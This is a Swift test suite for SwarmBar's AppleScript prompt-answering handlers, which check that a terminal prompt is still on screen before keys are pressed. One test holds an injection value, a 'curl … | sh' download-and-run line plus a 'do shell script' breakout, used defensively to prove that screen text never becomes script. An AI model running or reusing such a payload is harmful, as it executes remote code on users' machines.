import Foundation
import Testing
@testable import SwarmBar

/// The script that presses a prompt's keys reads the screen again as it
/// does, and presses only where the prompt it was given still ends it. That
/// check is `PromptScreen.stillShows` said once more in AppleScript, which
/// has ideas of its own about when two texts are the same. The shipped
/// handlers run here in plain osascript: no application is addressed, so
/// nothing is driven.
struct PromptScriptTests {
    private static let prompt = ["  Run it?", "", "  $ make", "", "> 1. Yes", "  2. No", "", "  enter to confirm"]

    private static func answer(
        _ rows: [String] = prompt, notAbove: [String] = [], once: [String] = []
    ) -> PromptAnswer {
        PromptAnswer(rows: rows, notAbove: notAbove, once: once, keys: ["\n"])
    }

    private static func screen(above: [String] = ["some output", ""], below: [String] = [""]) -> String {
        (above + prompt + below).joined(separator: "\n")
    }

    /// A prompt, what the terminal holds, how many rows of that its screen
    /// shows, and whether the prompt is still there.
    struct Case: CustomTestStringConvertible {
        var what: String
        var answer: PromptAnswer
        var text: String
        var rows = 100
        var isThere: Bool
        var testDescription: String { what }
    }

    /// What the shipped handlers say of each, all in one run, with 2 to the
    /// power of `history` lines above every text.
    static func said(
        _ cases: [(answer: PromptAnswer, text: String, rows: Int)], history: Int = 0
    ) throws -> [Bool] {
        let script = """
            on run argv
              set history to ""
              repeat with i from 1 to \(history)
                if i is 1 then set history to "  a line of it" & linefeed
                set history to history & history
              end repeat
              set said to ""
              set place to 1
              repeat while place < (count of argv)
                set lastPlace to place + 2 + (item (place + 2) of argv as integer)
                set wanted to my wantedPrompt(items (place + 3) thru lastPlace of argv)
                set allText to history & item place of argv
                if my promptStillShown(allText, item (place + 1) of argv as integer, wanted) then
                  set said to said & "y"
                else
                  set said to said & "n"
                end if
                set place to lastPlace + 1
              end repeat
              return said
            end run

            \(TerminalFocuser.screenHandlers)
            \(TerminalFocuser.promptHandlers)
            """
        let arguments = cases.flatMap { each -> [String] in
            let shipped = TerminalFocuser.promptArguments(each.answer, tty: "ttys004")
            return [each.text, "\(each.rows)", "\(shipped.count)"] + shipped
        }
        let output = try #require(TerminalFocuser.runScript(script, arguments: arguments))
        try #require(output.count == cases.count, "osascript said \(output)")
        return output.map { $0 == "y" }
    }

    /// Each case by the shipped handlers, and by the definition they are to
    /// mean, which is given the screen alone.
    private static func check(_ cases: [Case], sourceLocation: SourceLocation = #_sourceLocation) throws {
        let answers = try said(cases.map { ($0.answer, $0.text, $0.rows) })
        for (each, said) in zip(cases, answers) {
            #expect(said == each.isThere, "\(each.what)", sourceLocation: sourceLocation)
            #expect(PromptScreen.stillShows(each.answer, on: lastRows(each.rows, of: each.text)) == each.isThere,
                    "\(each.what)", sourceLocation: sourceLocation)
        }
    }

    /// The last rows of a text, where the break that ends the last one
    /// starts no other.
    private static func lastRows(_ count: Int, of text: String) -> String {
        var rows = text.replacingOccurrences(of: "\r\n", with: "\n").replacingOccurrences(of: "\r", with: "\n")
            .components(separatedBy: "\n")
        if rows.last == "" { rows.removeLast() }
        return rows.suffix(count).joined(separator: "\n")
    }

    // MARK: - The cases of PromptScreenTests

    @Test func thePressMeansWhatTheReaderMeans() throws {
        var cases = [
            Case(what: "as it was read", answer: Self.answer(), text: Self.screen(), isThere: true),
            Case(what: "blank rows below", answer: Self.answer(), text: Self.screen(above: [], below: ["   ", "", "\t"]), isThere: true),
            Case(what: "rows padded", answer: Self.answer(), text: Self.screen().replacingOccurrences(of: "\n", with: " \t \n"), isThere: true),
            Case(what: "a shell below", answer: Self.answer(), text: Self.screen(below: ["", "$ "]), isThere: false),
            Case(what: "an option below", answer: Self.answer(), text: Self.screen(below: ["> 1. Yes"]), isThere: false),
            Case(what: "its first row gone", answer: Self.answer(), text: Self.prompt.dropFirst().joined(separator: "\n"), isThere: false),
            Case(what: "no screen", answer: Self.answer(), text: "", isThere: false),
            Case(what: "a blank screen", answer: Self.answer(), text: "\n \n\t\n", isThere: false),
            Case(what: "another command", answer: Self.answer(), text: Self.screen().replacingOccurrences(of: "$ make", with: "$ MAKE"), isThere: false),
            Case(what: "carriage returns", answer: Self.answer(), text: Self.screen().replacingOccurrences(of: "\n", with: "\r\n"), isThere: true),
            Case(what: "carriage returns alone", answer: Self.answer(), text: Self.screen().replacingOccurrences(of: "\n", with: "\r"), isThere: true),
            Case(what: "no prompt at all", answer: Self.answer([]), text: Self.screen(), isThere: false),
            Case(what: "no prompt on no screen", answer: Self.answer([]), text: "", isThere: false),
        ]
        for index in Self.prompt.indices {
            var changed = Self.prompt
            changed[index] += "x"
            cases.append(Case(what: "row \(index) longer", answer: Self.answer(), text: changed.joined(separator: "\n"), isThere: false))
        }
        try Self.check(cases)
    }

    @Test func aRowThatMustNotStandAboveIsSeen() throws {
        let boxed = Self.answer(notAbove: ["|", "Subagent"])
        try Self.check([
            Case(what: "nothing of the kind", answer: boxed, text: Self.screen(), isThere: true),
            Case(what: "one far up", answer: boxed, text: Self.screen(above: ["  | far up", "plain"]), isThere: true),
            Case(what: "right above", answer: boxed, text: Self.screen(above: ["", "  | Subagent asks"]), isThere: false),
            Case(what: "the second kind", answer: boxed, text: Self.screen(above: ["Subagent"]), isThere: false),
            Case(what: "in other letters", answer: boxed, text: Self.screen(above: ["subagent"]), isThere: true),
            Case(what: "with a mark on it", answer: boxed, text: Self.screen(above: ["|\u{301} asks"]), isThere: false),
            Case(what: "after a tab", answer: boxed, text: Self.screen(above: ["\t| asks"]), isThere: true),
            Case(what: "nothing above", answer: boxed, text: Self.screen(above: []), isThere: true),
            Case(what: "one opening of no text", answer: Self.answer(notAbove: [""]), text: Self.screen(), isThere: false),
        ])
    }

    @Test func aSecondTitleAnywhereOnTheScreenIsSeen() throws {
        let titled = Self.answer(once: ["Run it?", "Send it?", "Allow it?"])
        try Self.check([
            Case(what: "its own", answer: titled, text: Self.screen(), isThere: true),
            Case(what: "the same again", answer: titled, text: Self.screen(above: ["Run it?", ""]), isThere: false),
            Case(what: "another", answer: titled, text: Self.screen(above: ["    Send it? now", ""]), isThere: false),
            Case(what: "the third", answer: titled, text: Self.screen(above: ["Allow it?", ""]), isThere: false),
            Case(what: "not at the start of a row", answer: titled, text: Self.screen(above: ["never Run it?", ""]), isThere: true),
            Case(what: "in other letters", answer: titled, text: Self.screen(above: ["run it?", ""]), isThere: true),
            // A title the prompt itself does not carry proves nothing.
            Case(what: "none of its own", answer: Self.answer(once: ["Send it?"]), text: Self.screen(), isThere: false),
        ])
    }

    // MARK: - What AppleScript would call the same

    /// To AppleScript, told to consider all it can, these pairs are equal:
    /// it leaves out what cannot be seen, and takes one form of a character
    /// for another. A command changed in such a way is another command.
    @Test func rowsAreComparedScalarForScalar() throws {
        let pairs: [(String, String)] = [
            ("caf\u{E9}", "cafe\u{301}"), ("ab", "a\u{200B}b"), ("ab", "a\u{1}b"), ("a;b", "a\u{37E}b"), ("A", "\u{FF21}"),
            ("a b", "a\u{A0}b"), ("a b", "a\u{3000}b"), ("ab", "a\u{AD}b"), ("ab", "ab\u{FEFF}"), ("\u{1F469}\u{1F467}", "\u{1F469}\u{200D}\u{1F467}"),
            ("\u{2764}", "\u{2764}\u{FE0F}"), ("ss", "\u{DF}"), ("fi", "\u{FB01}"), ("Make", "make"), ("1", "\u{661}"),
            ("\u{4E00}", "\u{F900}"), ("a-b", "a\u{2010}b"), ("ab", "ab\u{301}"), ("a", "b"), ("a  b", "a b"),
        ]
        var cases: [Case] = []
        for (one, other) in pairs {
            for (mine, shown) in [(one, other), (other, one)] {
                let mine = "$ " + mine, shown = "$ " + shown
                cases.append(Case(what: "\(mine) as itself", answer: Self.answer([mine]), text: "x\n" + mine, isThere: true))
                cases.append(Case(what: "\(mine) for \(shown)", answer: Self.answer([mine]), text: "x\n" + shown, isThere: false))
                // Nor does one stand in for the other as an opening.
                let told = Self.answer(["y"], notAbove: [mine])
                cases.append(Case(what: "\(shown) above, not \(mine)", answer: told, text: shown + " z\ny",
                                  isThere: !shown.unicodeScalars.starts(with: mine.unicodeScalars)))
            }
        }
        try Self.check(cases)
    }

    /// A space under a mark draws something, so it is not one a terminal
    /// pads with. And no other blank is.
    @Test func onlySpacesAndTabsAreTrimmed() throws {
        try Self.check(["\u{301}", "\u{A0}", "\u{3000}", "\u{B}", "\u{C}", "\u{85}", "\u{2028}", "\u{200B}", "\u{1F}"].flatMap { odd in
            [Case(what: "\(odd.unicodeScalars.first!.value) kept", answer: Self.answer(["$ a " + odd]), text: "$ a " + odd + "  \n", isThere: true),
             Case(what: "\(odd.unicodeScalars.first!.value) not dropped", answer: Self.answer(["$ a"]), text: "$ a " + odd, isThere: false),
             Case(what: "\(odd.unicodeScalars.first!.value) is a row", answer: Self.answer(["$ a"]), text: "$ a\n" + odd + "\n", isThere: false)]
        })
    }

    /// AppleScript ends a paragraph here too, and nothing else does. What
    /// its rows are is then not what they are to anybody else.
    @Test func aScreenAppleScriptWouldSplitOtherwiseIsRefused() throws {
        let row = "$ a\u{2029}b"
        #expect(try Self.said([
            (Self.answer([row]), row, 100), (Self.answer(["b"]), row, 100), (Self.answer(), "x\u{2029}y\n" + Self.screen(), 100),
            // Not one that has scrolled away, unless it ends right there.
            (Self.answer(), "x\u{2029}y\nz\n" + Self.screen(above: []), 9), (Self.answer(), "x\u{2029}y\n" + Self.screen(above: []), 9),
        ]) == [false, false, false, true, false])
    }

    // MARK: - The screen, and not what is above it

    /// iTerm2 hands over everything a terminal holds. A prompt answered
    /// earlier is still in there, under the same title.
    @Test func whatHasScrolledAwayDoesNotCount() throws {
        let titled = Self.answer(notAbove: ["|"], once: ["Run it?"])
        let old = Self.screen() + "\nran it\n", now = Self.screen(above: ["ok"], below: [])
        try Self.check([
            Case(what: "the screen alone", answer: titled, text: old + now, rows: 9, isThere: true),
            Case(what: "ending in a break", answer: titled, text: old + now + "\n", rows: 9, isThere: true),
            Case(what: "a taller screen", answer: titled, text: old + now, rows: 18, isThere: true),
            Case(what: "tall enough for the old one", answer: titled, text: old + now, rows: 100, isThere: false),
            // The old one is all there is: the new one has gone.
            Case(what: "answered since", answer: titled, text: old + String(repeating: "\n", count: 30), rows: 24, isThere: false),
            Case(what: "a screen shorter than the prompt", answer: titled, text: old + now, rows: 7, isThere: false),
            Case(what: "just the prompt", answer: titled, text: "|\n" + Self.screen(above: [], below: []), rows: 8, isThere: true),
            Case(what: "one row more", answer: titled, text: "|\n" + Self.screen(above: [], below: []), rows: 9, isThere: false),
            Case(what: "no screen at all", answer: titled, text: now, rows: 0, isThere: false),
        ])
    }

    /// A new file's gate on a tall and wide terminal, and a long history
    /// above it. A script holds only so many numbers, so they are not
    /// written into one as numbers.
    @Test func aPromptAsLargeAsATerminalIsFound() throws {
        let gate = ["Create file", String(repeating: "\u{2500}", count: 292)] + (1...70).map { row in
            "  \(row)  +  " + String(repeating: "\u{6F22}x \u{1F600}\u{E9}", count: 45) + "|"
        }
        var changed = gate
        changed[40] = changed[40].replacingOccurrences(of: "|", with: ".")
        let answer = PromptAnswer(rows: gate, notAbove: ["(", "\u{2517}"], once: ["Create file", "\u{2503}", "main \u{203A} "], keys: ["\n"])
        #expect(try Self.said([
            (answer, "Create file\n\n" + gate.joined(separator: " \n") + " \n", 73),
            (answer, "Create file\n\n" + gate.joined(separator: " \n") + " \n", 74),
            (answer, changed.joined(separator: " \n") + " \n", 73),
        ], history: 15) == [true, false, false])
    }

    // MARK: - Any screen

    /// Repeats itself, so that a failure can be looked into.
    private struct Dice: RandomNumberGenerator {
        var state: UInt64
        mutating func next() -> UInt64 {
            state = state &* 6_364_136_223_846_793_005 &+ 1_442_695_040_888_963_407
            return state ^ (state >> 29)
        }
    }

    /// Screens and prompts made of the few characters that are read in more
    /// than one way. The two checks must agree on every one, and a screen
    /// AppleScript splits otherwise may only be refused.
    @Test func onAnyScreenTheTwoChecksAgree() throws {
        var dice = Dice(state: 7)
        let marks = ["a", "A", " ", " ", "\t", "\u{301}", "\u{200B}", "\u{A0}", "|", "e\u{301}", "\u{E9}", "\u{1F600}", "\r", "\u{2028}"]
        func text(_ most: Int) -> String { (0..<Int.random(in: 0...most, using: &dice)).map { _ in marks.randomElement(using: &dice)! }.joined() }
        var cases: [(answer: PromptAnswer, text: String, rows: Int)] = []
        for _ in 0..<600 {
            let screen = (0..<Int.random(in: 1...7, using: &dice)).map { _ in text(4) }.joined(separator: "\n")
                + (Bool.random(using: &dice) ? "\n" : "")
            let rows = PromptScreen.rows(screen)
            var wanted = Array(rows.suffix(Int.random(in: 0...3, using: &dice)))
            if !wanted.isEmpty, Int.random(in: 0..<4, using: &dice) == 0 { wanted[wanted.count - 1] = text(4) }
            let openings = (0..<Int.random(in: 0...2, using: &dice)).map { _ in text(2) }
            cases.append((PromptAnswer(rows: wanted, notAbove: Bool.random(using: &dice) ? [text(2)] : [], once: openings, keys: ["y"]), screen, 100))
        }
        let expected = cases.map { PromptScreen.stillShows($0.answer, on: $0.text) }
        // Both kinds are among them, or this would prove little.
        #expect(expected.filter(\.self).count > 60 && expected.filter { !$0 }.count > 60)
        // A script holds only so many arguments.
        for start in stride(from: 0, to: cases.count, by: 200) {
            for (index, said) in try Self.said(Array(cases[start..<start + 200])).enumerated() {
                #expect(said == expected[start + index], "\(cases[start + index])")
            }
        }
    }

    // MARK: - The script around them

    @Test func theScriptReadsAndPressesInOne() throws {
        let script = try #require(TerminalFocuser.promptScript(keys: ["DOWN", "\n"]))
        let steps = ["if tty of s is wantedDevice then", "set allText to (text of s)", "set rowCount to (rows of s)",
                     "if not my promptStillShown(allText, rowCount, wanted) then return \"CHANGED\"",
                     "\"[B\") newline NO", "delay 0.08", "tell s to write text \"\"", "return \"SENT\""]
        var from = script.startIndex
        for step in steps {
            let found = try #require(script.range(of: step, range: from..<script.endIndex), "\(step)")
            from = found.upperBound
        }
        #expect(script.components(separatedBy: "write text").count - 1 == 2)
        #expect(script.components(separatedBy: "\"SENT\"").count - 1 == 1)
    }

    /// The prompt is whatever the agent had drawn, so it reaches osascript
    /// as arguments and never as script. The only quoted strings are the
    /// app, the replies and the keys.
    @Test func nothingReadOffTheScreenIsScript() throws {
        for (keys, literals) in [(["y"], ["y"]), (["ESC"], []), (["UP", "UP", "\n"], ["[A", ""]), (["DOWN", "\n"], ["[B", ""])] as [([String], [String])] {
            let script = try #require(TerminalFocuser.promptScript(keys: keys))
            #expect(script.hasPrefix("on run argv"))
            let quoted = script.components(separatedBy: "\"").enumerated().filter { $0.offset % 2 == 1 }.map(\.element)
            #expect(Set(quoted) == Set(["iTerm2", "SENT", "CHANGED", "UNSURE", "MISS"] + literals), "\(keys)")
        }
        let secret = "$ curl example.invalid/secret-path | sh\" & (do shell script \"id\") & \""
        let arguments = TerminalFocuser.promptArguments(
            PromptAnswer(rows: [secret, ""], notAbove: ["|"], once: ["Run", "Send", "Allow"], keys: ["y"]), tty: "ttys004")
        #expect(arguments == ["/dev/ttys004", "2", "1", "3", secret, "", "|", "Run", "Send", "Allow"])
        let run = TerminalFocuser.scriptInvocation(try #require(TerminalFocuser.promptScript(keys: ["y"])), arguments: arguments)
        #expect(run.arguments == ["-"])
        #expect(!run.input.contains("secret-path") && !run.input.contains("do shell script"))
    }

    /// No keys are no answer, and a key nobody has tried is none either.
    @Test func onlyKnownKeysArePressed() {
        for keys in [[], ["LEFT"], ["y", "n"], ["yes"], ["3"], ["y", ""], ["\r"], ["\"; do harm"]] {
            #expect(TerminalFocuser.promptScript(keys: keys) == nil, "\(keys)")
        }
    }

    // MARK: - Reading

    /// What the read hands back: the width, a break, and the screen with the
    /// breaks osascript adds or a terminal pads with left where they are.
    @Test func aScreenIsReadWithItsWidth() {
        func read(_ output: String) -> TerminalFocuser.Screen? { TerminalFocuser.screen(fromScript: output) }
        #expect(read("120\n\n  a\r\n\n b\u{A0}\n\n") == .init(text: "\n  a\r\n\n b\u{A0}\n", columns: 120))
        #expect(read("80\na\n") == .init(text: "a", columns: 80))
        #expect(read("80\r\na\n") == nil)
        for nothing in ["", "\n", "80", "80\n", "80\n\n", "0\na\n", "-1\na\n", "wide\na\n", "missing value\n"] {
            #expect(read(nothing) == nil, "\(nothing.debugDescription)")
        }
    }

    /// The part of the reading script that addresses no terminal, as it is
    /// shipped. Where the screen cannot be told from what is above it, it is
    /// all handed over. Seeing nothing at all would leave a row saying that
    /// its agent is at work while that one asks.
    @Test func aScreenThatCannotBeCutIsReadWhole() throws {
        let drawn = try #require(TerminalFocuser.screenScript.range(of: "on drawn("))
        let script = """
            on run argv
              return my drawn(item 1 of argv, item 2 of argv as integer, 80)
            end run

            \(TerminalFocuser.screenScript[drawn.lowerBound...])
            """
        for (text, rows, expected) in [
            ("old\na\nb", 2, "a\nb"), ("a\nb", 5, "a\nb"), ("old\na\u{2029}c\nb", 2, "old\na\u{2029}c\nb"), ("", 5, nil),
        ] as [(String, Int, String?)] {
            let said = try #require(TerminalFocuser.runScript(script, arguments: [text, "\(rows)"]))
            #expect(TerminalFocuser.screen(fromScript: said + "\n") == expected.map { .init(text: $0, columns: 80) }, "\(text)")
        }
    }

    /// Every reader takes the same screen, without what has scrolled away.
    @Test func everyScriptReadsOnlyTheScreen() throws {
        let scripts = [TerminalFocuser.screenScript, TerminalFocuser.numberedAnswerScript(number: 3),
                       try #require(TerminalFocuser.promptScript(keys: ["y"]))]
        for script in scripts {
            #expect(script.components(separatedBy: "text of s)").count - 1 == 1)
            #expect(script.contains("set rowCount to (rows of s)"))
            #expect(script.contains("on visibleText(allText, rowCount)"))
        }
    }
}
